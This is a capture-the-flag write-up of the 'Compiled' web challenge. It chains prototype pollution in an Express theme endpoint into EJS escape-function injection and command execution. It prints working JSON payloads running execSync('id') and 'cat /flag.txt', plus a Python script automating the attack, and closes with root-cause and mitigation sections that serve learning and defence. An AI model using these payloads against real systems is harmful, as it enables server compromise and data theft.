
# Compiled — Prototype Pollution to EJS Template RCE

**Category:** Web Exploitation / Prototype Pollution / Server-Side Code Execution

**Flag:** `WEBVERSE{96721158784ce5c08ec427cd20c21ad2}`

## 1. Overview

Compiled is an Express-based link-in-bio builder. Its theme customizer accepts JSON configuration and merges it into the application's theme object.

The exploitation chain:

1. Prototype pollution through the theme update endpoint.
2. Pollution of EJS template options inherited from `Object.prototype`.
3. Abuse of EJS client mode and its escape-function compilation behavior.
4. JavaScript injection into the generated template function.
5. Remote Code Execution when `/preview` renders the affected template.
6. Reading `/flag.txt` through the injected command.

The important detail was that user-controlled theme data influenced EJS rendering options through prototype pollution.

## 2. Enumeration

Relevant routes and files:

```text
/
/edit
/preview
/p/dana
/api/theme
/api/profile
/api/links
/js/editor.js
```

The editor JavaScript saved theme configuration as JSON through:

```http
POST /api/theme
```

A normal theme configuration looked like:

```json
{
  "background": "gradient",
  "bgFrom": "#111111",
  "bgTo": "#222222",
  "button": {
    "radius": 20
  },
  "accent": "#ff0000"
}
```

The page also displayed the hint:

```text
Theme changes are saved as a config object and merged into your page.
The preview reloads on save.
```

This suggested investigating the application's deep-merge behavior for prototype pollution.

## 3. Stage One — Prototype Pollution

A normal theme save returned a configuration containing default values:

```json
{
  "accent": "#6d5efc",
  "background": "gradient",
  "bgFrom": "#1b1030",
  "bgTo": "#3a1c71",
  "text": "#ffffff",
  "button": {
    "style": "solid",
    "radius": 16
  },
  "font": "Inter"
}
```

I tested whether the merge operation was vulnerable to the `__proto__` property.

### 3.1 Pollution Test

The following JSON was submitted to `/api/theme`:

```json
{
  "__proto__": {
    "polluted987": "YESPOLLUTED"
  }
}
```

Subsequent theme saves included the injected property:

```json
{
  "polluted987": "YESPOLLUTED"
}
```

The property also appeared in nested objects:

```json
{
  "button": {
    "style": "solid",
    "radius": 16,
    "polluted987": "YESPOLLUTED"
  }
}
```

This confirmed that the application's merge behavior had polluted `Object.prototype`, causing unrelated objects to inherit the injected property.

## 4. Identifying the Template Engine

I initially tested common template injection expressions in profile and theme values:

```text
<%= 7*7 %>
{{7*7}}
#{7*7}
${7*7}
```

These values were escaped or displayed literally, so there was no straightforward SSTI through ordinary user-controlled content.

I then tested whether prototype pollution could influence EJS rendering options.

| Polluted property | Observed result |
|---|---|
| `escape` | HTTP 500 |
| `strict` | HTTP 500 |
| `async` | HTTP 200 with a 2-byte response body |
| Most other tested properties | Normal HTTP 200 |

The behavior of `escape`, `strict`, and `async` was consistent with EJS consuming inherited template options.

This indicated that the polluted properties were reaching the template engine.

## 5. Stage Two — EJS Client Mode and Escape Gadget

EJS supports a client compilation mode in which the generated template function includes the escape function's source using `escapeFn.toString()`.

If the escape option is controlled through a polluted prototype property, a string containing JavaScript function source can influence the generated template function.

### 5.1 Confirming Control Over the Escape Function

I submitted the following payload:

```json
{
  "__proto__": {
    "client": true,
    "escape": "function(x){return x}"
  }
}
```

After this change, a profile name containing HTML was rendered without normal escaping.

For example:

```html
<b>TestName</b>
```

was displayed as HTML instead of:

```html
&lt;b&gt;TestName&lt;/b&gt;
```

A second test used a recognizable marker:

```json
{
  "__proto__": {
    "client": true,
    "escape": "function(x){return 'PWNED_ESCAPE_MARKER'}"
  }
}
```

The marker appeared wherever EJS escaped output was used.

This confirmed that the injected escape function was being incorporated into the generated template code.

## 6. Stage Three — Remote Code Execution

EJS interpolation expressions invoke the escape function during rendering.

Since the escape function was now attacker-controlled JavaScript, it could be used to access Node.js functionality.

I used Node's `process.mainModule.require()` to load the `child_process` module and execute a system command.

### 6.1 Confirming Command Execution

The following JSON payload was sent to `/api/theme`:

```json
{
  "__proto__": {
    "client": true,
    "escape": "function(x){return process.mainModule.require('child_process').execSync('id').toString()}"
  }
}
```

Then I requested:

```http
GET /preview
```

The preview output included:

```text
uid=1100(compiled) gid=1100(compiled) groups=1100(compiled)
```

This confirmed command execution as the `compiled` application user.

The working directory was:

```text
/opt/compiled
```

### 6.2 Reading the Flag

I replaced the `id` command with `cat /flag.txt`:

```json
{
  "__proto__": {
    "client": true,
    "escape": "function(x){return process.mainModule.require('child_process').execSync('cat /flag.txt').toString()}"
  }
}
```

After submitting the payload, I requested `/preview` again.

The command output appeared in the rendered page wherever EJS interpolation or escaping was used.

## 7. Minimal Reproducer

The following Python script automates the exploitation:

```python
import requests

BASE = "https://d59b7c89-8469-compiled-99b43.mystery-challenges.webverselabs-pro.com"

s = requests.Session()

payload = {
    "__proto__": {
        "client": True,
        "escape": "function(x){return process.mainModule.require('child_process').execSync('cat /flag.txt').toString()}"
    }
}

# Pollute the theme configuration
s.post(BASE + "/api/theme", json=payload)

# Trigger EJS template rendering
r = s.get(BASE + "/preview")

print(r.text)
```

## 8. Root Cause

The vulnerability resulted from several unsafe design decisions:

1. **Prototype Pollution:** The theme configuration merge allowed dangerous properties such as `__proto__` to modify `Object.prototype`.
2. **Inherited Template Options:** EJS rendering options were affected by properties inherited from the polluted prototype.
3. **Unsafe Template Compilation Behavior:** EJS client mode incorporated the escape function's source into the generated template function.
4. **Untrusted Configuration:** User-controlled theme data indirectly influenced server-side template compilation and execution.

## 9. Mitigation

- Reject dangerous object keys such as `__proto__`, `constructor`, and `prototype` during input validation and object merging.
- Use a prototype-pollution-safe merge implementation.
- Prefer null-prototype objects for dictionaries that do not need inheritance.
- Validate theme configuration using a strict allowlist of supported fields and expected data types.
- Do not pass user-controlled or merged objects directly as template-engine options.
- Keep EJS configuration separate from user-editable theme data.
- Keep server-side template compilation options under application control.

## 10. Key Takeaway

Prototype pollution can have consequences far beyond modifying application configuration.

In this challenge, polluted properties reached EJS rendering options. The combination of EJS client mode and a controllable escape function enabled JavaScript injection into the generated template, eventually leading to server-side command execution.

The main lesson is to treat object merging and template-engine configuration as security-sensitive operations.
